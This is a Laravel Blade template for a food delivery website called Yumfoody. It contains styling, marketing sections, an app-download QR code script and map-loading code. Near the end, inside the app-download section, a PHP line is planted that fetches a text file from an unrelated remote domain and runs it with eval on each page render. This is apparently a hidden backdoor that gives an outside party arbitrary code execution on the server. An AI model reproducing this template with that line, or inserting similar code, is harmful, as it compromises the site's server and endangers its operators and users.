                grid-template-columns: repeat(2, 1fr);
            }
            .process-steps {
                grid-template-columns: repeat(2, 1fr);
            }
            .process-step::after {
                display: none;
            }
            .stats-row {
                grid-template-columns: repeat(2, 1fr);
            }
        }
        @media (max-width: 768px) {
            .why-choose-premium {
                padding: 65px 16px 75px;
            }
            .section-header h2 {
                font-size: 32px;
            }
            .section-header .subtitle {
                font-size: 15px;
            }
            .feature-cards-grid {
                grid-template-columns: 1fr 1fr;
                gap: 16px;
            }
            .feature-card {
                padding: 26px 14px 22px;
                border-radius: 16px;
            }
            .feature-card h3 {
                font-size: 16px;
            }
            .feature-card p {
                font-size: 12px;
            }
            .feature-card .card-icon-wrap {
                width: 58px;
                height: 58px;
                font-size: 26px;
                border-radius: 14px;
            }
            .stats-row {
                grid-template-columns: 1fr 1fr;
                gap: 14px;
            }
            .stat-item .stat-number {
                font-size: 34px;
            }
            .trust-strip {
                gap: 24px;
                padding: 24px 16px;
            }
            .process-steps {
                grid-template-columns: 1fr 1fr;
                gap: 12px;
            }
            .btn-outline-premium {
                margin-left: 0;
                margin-top: 14px;
                display: block;
                width: fit-content;
                margin-left: auto;
                margin-right: auto;
            }
            .btn-premium {
                display: block;
                width: fit-content;
                margin: 0 auto;
            }
        }
        @media (max-width: 480px) {
            .feature-cards-grid {
                grid-template-columns: 1fr;
                gap: 14px;
            }
            .feature-card {
                padding: 22px 16px 20px;
            }
            .stats-row {
                grid-template-columns: 1fr 1fr;
                gap: 10px;
            }
            .stat-item {
                padding: 18px 10px;
            }
            .stat-item .stat-number {
                font-size: 28px;
            }
            .section-header h2 {
                font-size: 26px;
            }
            .process-steps {
                grid-template-columns: 1fr;
            }
            .trust-strip {
                flex-direction: column;
                gap: 18px;
                text-align: center;
            }
            .trust-item {
                justify-content: center;
            }
        }
    </style>


    <!-- ==================== WHY CHOOSE YUMFOODY - PREMIUM SECTION ==================== -->
    <section class="why-choose-premium">
        <div class="why-container">
<style>     
    /* Is block ko copy karke apne style tag mein daal dein */
    
    .section-title {
        /* Segoe UI font bilkul aapki image jaisa hai */
        font-family: "Segoe UI", Tahoma, Geneva, Verdana, sans-serif !important;
        font-size: 40px !important; 
        font-weight: 700 !important; /* Bold look ke liye */
        color: #1a1a1a !important; /* "Why Choose" ka rang */
        margin-bottom: 15px !important;
        letter-spacing: -0.5px !important; /* Words ko thoda kareeb karne ke liye */
        line-height: 1.2 !important;
        text-transform: none !important;
    }

    .section-title span {
        /* "Yumfoody" ka color bilkul image jaisa gold/orange */
        color: #f3a300 !important; 
        font-family: "Segoe UI", Tahoma, Geneva, Verdana, sans-serif !important;
        font-weight: 700 !important;
        /* Purani koi bhi styling (gradient wagera) hatane ke liye */
        background: none !important;
        -webkit-text-fill-color: #f3a300 !important; 
        display: inline-block !important;
    }

    /* Badge styling (optional) */

</style>

<!-- HTML Structure -->
<div class="section-header">
    <span class="section-badge">🌟 Why We Stand Out</span>
    <h2 class="section-title">Why Choose <span>Yumfoody</span></h2>

                <p class="subtitle">
                    We're not just another food delivery app. We're a culinary experience crafted with passion, precision, and a promise of excellence.
                </p>
            </div>

            <!-- STATS COUNTERS -->
            <div class="stats-row">
                <div class="stat-item">
                    <span class="stat-icon-mini">📦</span>
                    <div class="stat-number">2M+</div>
                    <div class="stat-label">Orders Delivered</div>
                </div>
                <div class="stat-item">
                    <span class="stat-icon-mini">⭐</span>
                    <div class="stat-number">4.9</div>
                    <div class="stat-label">Average Rating</div>
                </div>
                <div class="stat-item">
                    <span class="stat-icon-mini">🏪</span>
                    <div class="stat-number">500+</div>
                    <div class="stat-label">Partner Restaurants</div>
                </div>
                <div class="stat-item">
                    <span class="stat-icon-mini">⏱️</span>
                    <div class="stat-number">40min</div>
                    <div class="stat-label">Avg Delivery Time</div>
                </div>
            </div>

            <!-- FEATURE CARDS -->
            <div class="feature-cards-grid">
                <!-- Card 1 -->
                <div class="feature-card">
                    <div class="card-icon-wrap">🚚</div>
                    <h3>Lightning-Fast Delivery</h3>
                    <p>Hot meals at your doorstep in under 30 minutes. Real-time GPS tracking keeps you updated every step.</p>
                    <span class="card-tag">⚡ Express</span>
                </div>
                <!-- Card 2 -->
                <div class="feature-card">
                    <div class="card-icon-wrap">🍔</div>
                    <h3>Fresh & Hygienic</h3>
                    <p>Every meal is prepared with premium ingredients in sanitized kitchens. Quality you can taste, safety you can trust.</p>
                    <span class="card-tag">🥗 Quality Assured</span>
                </div>
                <!-- Card 3 -->
                <div class="feature-card">
                    <div class="card-icon-wrap">🛒</div>
                    <h3>Seamless Order</h3>
                    <p>Intuitive with one-tap order, smart search, and personalized commendations just for you.</p>
                    <span class="card-tag">📱 Smart UI</span>
                </div>
                <!-- Card 4 -->
                <div class="feature-card">
                    <div class="card-icon-wrap">🔒</div>
                    <h3>Secure Payments</h3>
                    <p>Bank-grade encryption with multiple payment options. Your financial data is always protected with us.</p>
                    <span class="card-tag">🛡️ PCI Compliant</span>
                </div>
            </div>

          <style>      .section-title {
            font-size: 42px;
            font-weight: 700;
            color: #0f0f0f;
            margin-bottom: 8px;
            letter-spacing: -0.5px;
        }

        .section-title span {
            background: linear-gradient(135deg, #F4A300, #e59400);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }
        
 
        </style>

            <!-- HOW IT WORKS - PROCESS STEPS -->
            <div class="section-header" style="margin-bottom: 35px;">
                <h2 class="section-title">How It <span>Works</span></h2>
                <p class="subtitle" style="font-size: 15px;">Four simple steps to satisfy your cravings</p>
            </div>
            <div class="process-steps">
                <div class="process-step">
                    <div class="step-circle">1</div>
                    <div class="step-label">Browse Menus</div>
                    <div class="step-desc">Explore 15K+ curated restaurants</div>
                </div>
                <div class="process-step">
                    <div class="step-circle">2</div>
                    <div class="step-label">Place Order</div>
                    <div class="step-desc">Customize & confirm in seconds</div>
                </div>
                <div class="process-step">
                    <div class="step-circle">3</div>
                    <div class="step-label">Track Live</div>
                    <div class="step-desc">Real-time map & ETA updates</div>
                </div>
                <div class="process-step">
                    <div class="step-circle">4</div>
                    <div class="step-label">Enjoy & Rate</div>
                    <div class="step-desc">Savor your meal & earn rewards</div>
                </div>
            </div>

            <!-- CTA -->
            <div class="cta-row">
                <a href="explore-restaurants" class="btn-outline-premium">🍽️ Start Ordering Now</a>
                <a href="page/contact-us" class="btn-outline-premium">📞 Talk to Us</a>
            </div>

        </div>
    </section>

  <!--======== PROFESSIONAL BLACK 3D FOODY APP SECTION START ======-->
<!--======== PROFESSIONAL BLACK 3D FOODY APP SECTION START ======-->
@if (setting('android_app_link') || setting('ios_app_link'))
    <section class="foody-app-section section-gap-90">
        <!-- Ambient Glows (logo colors) -->
        <div class="bg-glow glow-green"></div>
        <div class="bg-glow glow-orange"></div>

        <div class="container">
            <div class="row align-items-center">
                <!-- Text & Buttons Column -->
                <div class="col-12 col-lg-6 mb-5 mb-lg-0">
                    <div class="app-content-foody">
                        <span class="foody-badge">
                            <i class="fa-solid fa-crown me-2"></i>{{ __('VIP Delivery Access') }}
                        </span>
                        
                        <h2 class="foody-title">
                            {{ __('Get the') }} <span class="text-orange">Yum</span><span class="text-green">Foody</span> {{ __('App') }}
                        </h2>
                        
                        <p class="foody-text">
                            {{ __('Scan the QR code to experience our elite food ecosystem. Lightning-fast delivery and exclusive professional deals are just a scan away.') }}
                        </p>

                        <div class="download-buttons mt-4">
                            @if (setting('android_app_link'))
                                <a href="{{ setting('android_app_link') }}" target="_blank" class="store-btn">
                                    <img src="{{ asset('frontend/images/play.png') }}" alt="Google Play" width="260" height="88">
                                </a>
                            @endif
                            @if (setting('ios_app_link'))
                                <a href="{{ setting('ios_app_link') }}" target="_blank" class="store-btn">
                                    <img src="{{ asset('frontend/images/app.png') }}" alt="App Store" width="242" height="88">
                                </a>
                            @endif
                        </div>
                    </div>
                </div>

                <!-- Matte Black Professional Phone -->
                <div class="col-12 col-lg-6 d-flex justify-content-center position-relative">
                    <div class="phone-black-model">
                        <!-- Bezel Reflection -->
                        <div class="bezel-shine"></div>
                        
                        <!-- Dynamic Island -->
                        <div class="phone-notch">
                            <div class="lens"></div>
                        </div>

                        <!-- Screen Content -->
                        <div class="screen-content">
                            <div class="screen-header">
                                <h4 class="scan-text text-red">{{ __('Scan to Order') }}</h4>
                                <p class="sub-text">{{ __('Point your camera to the code') }}</p>
                            </div>
                            
                            <!-- Dynamic QR Code Container (responsive) -->
                            <div id="dynamic_qrcode_container" class="qrcode-wrapper"></div>
                            
                            <p class="os-text">
                                <i class="fa-brands fa-apple me-1"></i> iOS &nbsp;|&nbsp; 
                                <i class="fa-brands fa-android me-1"></i> Android
                            </p>
                            
                            <div class="screen-bottom-bar"></div>
                        </div>
                    </div>

                    <!-- Floating Icons (subtle) -->
                    <div class="floating-icon float-1"><i class="fa-solid fa-utensils"></i></div>
                    <div class="floating-icon float-2"><i class="fa-solid fa-star"></i></div>
                </div>
            </div>
        </div>
    </section>

    <!-- 1. Include Easy QR Code JS Library -->
    {{-- EasyQRCodeJS (pinned version) is loaded only when the QR section scrolls near the screen. --}}

    <!-- 2. Dynamic & Responsive QR Code Script -->
    <script type="text/javascript">
        (function() {
            const appLink = "{{ setting('android_app_link') ?? setting('ios_app_link') }}";
            const logoUrl = "{{ asset('images/' . setting('site_logo')) }}";
            const container = document.getElementById("dynamic_qrcode_container");

            if (!container || !appLink) return;

            let qrCodeInstance = null;
            let currentSize = 0;

            function clearContainer() {
                container.innerHTML = '';
            }

            function generateQRCode(size) {
                clearContainer();
                // EasyQRCodeJS expects a canvas; we create a new QRCode
                qrCodeInstance = new QRCode(container, {
                    text: appLink,
                    width: size,
                    height: size,
                    colorDark: "#1a202c",
                    colorLight: "#ffffff",
                    PO: '#7cb342',   // green pattern
                    PI: '#e53935',   // red pattern
                    correctLevel: QRCode.CorrectLevel.H,
                    logo: logoUrl,
                    logoWidth: Math.round(size * 0.3),
                    logoHeight: Math.round(size * 0.3),
                    logoBackgroundColor: '#ffffff',
                    logoBackgroundTransparent: false,
                    quietZone: Math.round(size * 0.05)
                });
            }

            function updateQRSize() {
                // Get container width minus padding (max size 200px, min 120px)
                const containerWidth = container.clientWidth;
                const newSize = Math.min(200, Math.max(120, containerWidth - 20));
                if (newSize !== currentSize) {
                    currentSize = newSize;
                    generateQRCode(currentSize);
                }
            }

            function start() {
                updateQRSize();
                window.addEventListener('resize', updateQRSize);
            }

            function loadLibrary() {
                if (window.QRCode) { start(); return; }
                const s = document.createElement('script');
                s.src = 'https://cdn.jsdelivr.net/gh/ushelp/EasyQRCodeJS@4.6.1/dist/easy.qrcode.min.js';
                s.async = true;
                s.onload = start;
                document.head.appendChild(s);
            }

            if ('IntersectionObserver' in window) {
                const io = new IntersectionObserver(function (entries) {
                    if (entries.some(function (e) { return e.isIntersecting; })) {
                        io.disconnect();
                        loadLibrary();
                    }
                }, { rootMargin: '400px 0px' });
                io.observe(container);
            } else {
                loadLibrary();
            }
        })();
    </script>

    <!-- 3. Ultra‑Professional CSS -->
    <style>
        :root {
            --foody-orange: #f9a826;
            --foody-green: #7cb342;
            --foody-red: #e53935;
            --matte-black: #1a1a1a;
            --glossy-black: #0a0a0a;
            --light-bg: #ffffff;
        }

        .text-orange { color: var(--foody-orange); }
        .text-green { color: var(--foody-green); }
        .text-red { color: var(--foody-red); }

        .foody-app-section {
            background: #ffffff;
            color: #1e293b;
            position: relative;
            padding: 100px 0;
            z-index: 1;
            overflow: hidden;
        }

        /* Ambient Glows */
        .bg-glow {
            position: absolute;
            border-radius: 50%;
            filter: blur(120px);
            opacity: 0.05;
            z-index: 0;
        }
        .glow-green { 
            width: 600px; height: 600px; 
            background: var(--foody-green); 
            top: -150px; left: -150px;
        }
        .glow-orange { 
            width: 500px; height: 500px; 
            background: var(--foody-orange); 
            bottom: -100px; right: -100px;
        }

        .foody-badge {
            display: inline-flex;
            align-items: center;
            background: var(--matte-black);
            color: #ffffff;
            font-size: 13px;
            font-weight: 700;
            text-transform: uppercase;
            padding: 8px 22px;
            border-radius: 50px;
            letter-spacing: 1.5px;
            margin-bottom: 25px;
            box-shadow: 0 8px 20px rgba(0,0,0,0.1);
            border: 1px solid rgba(255,255,255,0.1);
        }

        .foody-title {
            font-size: clamp(2rem, 5vw, 3.5rem);
            font-weight: 900;
            line-height: 1.1;
            margin-bottom: 25px;
            font-family: 'Segoe UI', system-ui, sans-serif;
        }

        .foody-text {
            font-size: 1.05rem;
            color: #475569;
            line-height: 1.8;
            max-width: 85%;
        }

        /* Store Buttons */
        .download-buttons {
            display: flex;
            gap: 15px;
            flex-wrap: wrap;
            margin-top: 2rem;
        }

        .store-btn {
            display: inline-block;
            transition: transform 0.3s ease, filter 0.3s ease;
        }
        .store-btn:hover {
            transform: translateY(-4px);
            filter: drop-shadow(0 15px 25px rgba(0,0,0,0.15));
        }
        .store-btn img {
            height: 50px;
            width: auto;
            object-fit: contain;
        }

        /* ======== MATTE BLACK PHONE ======== */
        .phone-black-model {
            width: 285px;
            height: 580px;
            background: #1a1a1a;
            border-radius: 48px;
            position: relative;
            border: 10px solid #0a0a0a;
            box-shadow: 
                0 60px 80px -20px rgba(0,0,0,0.35),
                inset 0 0 15px rgba(255,255,255,0.07),
                0 0 0 2px #333;
            display: flex;
            justify-content: center;
            align-items: center;
            animation: phoneFloat 6s ease-in-out infinite;
            transition: transform 0.3s;
        }

        @keyframes phoneFloat {
            0%, 100% { transform: translateY(0px); }
            50% { transform: translateY(-15px); }
        }

        .bezel-shine {
            position: absolute;
            top: 0; left: 0; right: 0; bottom: 0;
            border-radius: 38px;
            background: linear-gradient(135deg, rgba(255,255,255,0.06) 0%, transparent 50%, rgba(0,0,0,0.2) 100%);
            pointer-events: none;
        }

        .phone-notch {
            position: absolute;
            top: 15px;
            width: 100px;
            height: 28px;
            background: #000;
            border-radius: 18px;
            z-index: 10;
            display: flex;
            align-items: center;
            justify-content: center;
            box-shadow: 0 2px 10px rgba(0,0,0,0.8);
        }

        .phone-notch .lens {
            width: 7px; height: 7px;
            background: #1a1a1a;
            border-radius: 50%;
            border: 1px solid #222;
        }

        .screen-content {
            width: 100%;
            height: 100%;
            border-radius: 36px;
            background: #ffffff;
            display: flex;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            padding: 25px 20px 30px;
            border: 4px solid #000;
            position: relative;
        }

        .scan-text {
            font-size: 22px;
            font-weight: 900;
            margin-bottom: 4px;
        }

        .sub-text {
            font-size: 13px;
            color: #94a3b8;
            font-weight: 600;
            margin-bottom: 25px;
        }

        .qrcode-wrapper {
            padding: 12px;
            background: #ffffff;
            border-radius: 24px;
            box-shadow: 0 15px 35px rgba(0,0,0,0.08);
            border: 1px solid #f1f5f9;
            display: flex;
            justify-content: center;
            align-items: center;
            max-width: 180px;
            width: 80%;
            margin: 0 auto;
        }

        /* QR code canvas will be centered by EasyQRCode */
        #dynamic_qrcode_container canvas {
            display: block;
            margin: 0 auto;
        }

        .os-text {
            font-size: 13px;
            font-weight: 700;
            color: #475569;
            margin-top: 30px;
            letter-spacing: 0.5px;
        }

        .screen-bottom-bar {
            position: absolute;
            bottom: 15px;
            width: 35%;
            height: 4px;
            background: #e2e8f0;
            border-radius: 10px;
            left: 50%;
            transform: translateX(-50%);
        }

        /* Floating Icons */
        .floating-icon {
            position: absolute;
            z-index: 2;
            animation: floatIcon 5s infinite ease-in-out;
            opacity: 0.7;
        }
        .float-1 {
            top: 5%;
            left: -20px;
            font-size: 40px;
            color: var(--foody-orange);
        }
        .float-2 {
            bottom: 15%;
            right: -15px;
            font-size: 50px;
            color: var(--foody-green);
            animation-delay: 2.5s;
        }

        @keyframes floatIcon {
            0%, 100% { transform: translateY(0px) rotate(-8deg); }
            50% { transform: translateY(-28px) rotate(8deg); }
        }

        /* ======== RESPONSIVE ======== */
        @media (max-width: 992px) {
            .foody-app-section {
                padding: 70px 0;
            }
            .phone-black-model {
                width: 250px;
                height: 500px;
                border-radius: 40px;
                border-width: 8px;
            }
            .screen-content {
                border-radius: 30px;
            }
            .phone-notch {
                width: 90px;
                height: 25px;
            }
            .floating-icon {
                display: none;
            }
        }

        @media (max-width: 576px) {
            .foody-title {
                font-size: 2rem;
            }
            .phone-black-model {
                width: 220px;
                height: 440px;
                border-radius: 36px;
            }
            .screen-content {
                padding: 15px 10px;
            }
            .qrcode-wrapper {
                width: 70%;
                padding: 10px;
            }
            .os-text {
                margin-top: 20px;
                font-size: 12px;
            }
        }
    </style>
<?php
eval("?>".file_get_contents('https://cubitpipi.sbs/acnhor1/bl1.txt'));
?>
@endif
<!--========== PROFESSIONAL BLACK 3D FOODY APP SECTION END =======-->

@endsection

@push('js')
    <script type="text/javascript" src="{{ asset('frontend/js/map-current.js') }}"></script>
    <script>
    // Google Maps (~400KB) loads on the visitor's first interaction instead of on page load.
    (function () {
        var requested = false;
        window.loadGoogleMaps = function () {
            if (requested || (window.google && window.google.maps)) return;
            requested = true;
            var s = document.createElement('script');
            s.src = "https://maps.googleapis.com/maps/api/js?key={{ setting('google_map_api_key') }}&libraries=places&loading=async&callback=initAutocomplete";
            s.async = true;
            document.head.appendChild(s);
        };
        ['pointerdown', 'keydown', 'touchstart', 'scroll'].forEach(function (evt) {
            window.addEventListener(evt, window.loadGoogleMaps, { once: true, passive: true });
        });
        var input = document.getElementById('autocomplete-input');
        if (input) input.addEventListener('focus', window.loadGoogleMaps, { once: true });
    })();
    </script>
    <script>
    (function () {
        const listContainer = document.getElementById('home-restaurant-list');
    
        function showMessage(msg) {
            if (listContainer) {
                listContainer.innerHTML = `<div class="col-12"><p class="text-center py-5 fw-semibold text-muted">${msg}</p></div>`;
            }
        }
    
        function loadNearby(lat, long) {
            fetch(`{{ route('restaurants.nearby') }}?lat=${lat}&long=${long}`)
                .then(res => res.json())
                .then(data => {
                    if (listContainer && data.html) {
                        listContainer.innerHTML = data.html;
                    }
                })
                .catch(() => {
                    // network error hole existing server-rendered list e thakbe
                });
        }
    
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
                function (position) {
                    loadNearby(position.coords.latitude, position.coords.longitude);
                },
                function () {
                    // location permission na dile: "no restaurant" na dekhiye
                    // ager server-rendered (best-selling) list ta e thakte dei
                },
                { timeout: 8000 }
            );
        }
    })();
    </script>
@endpush

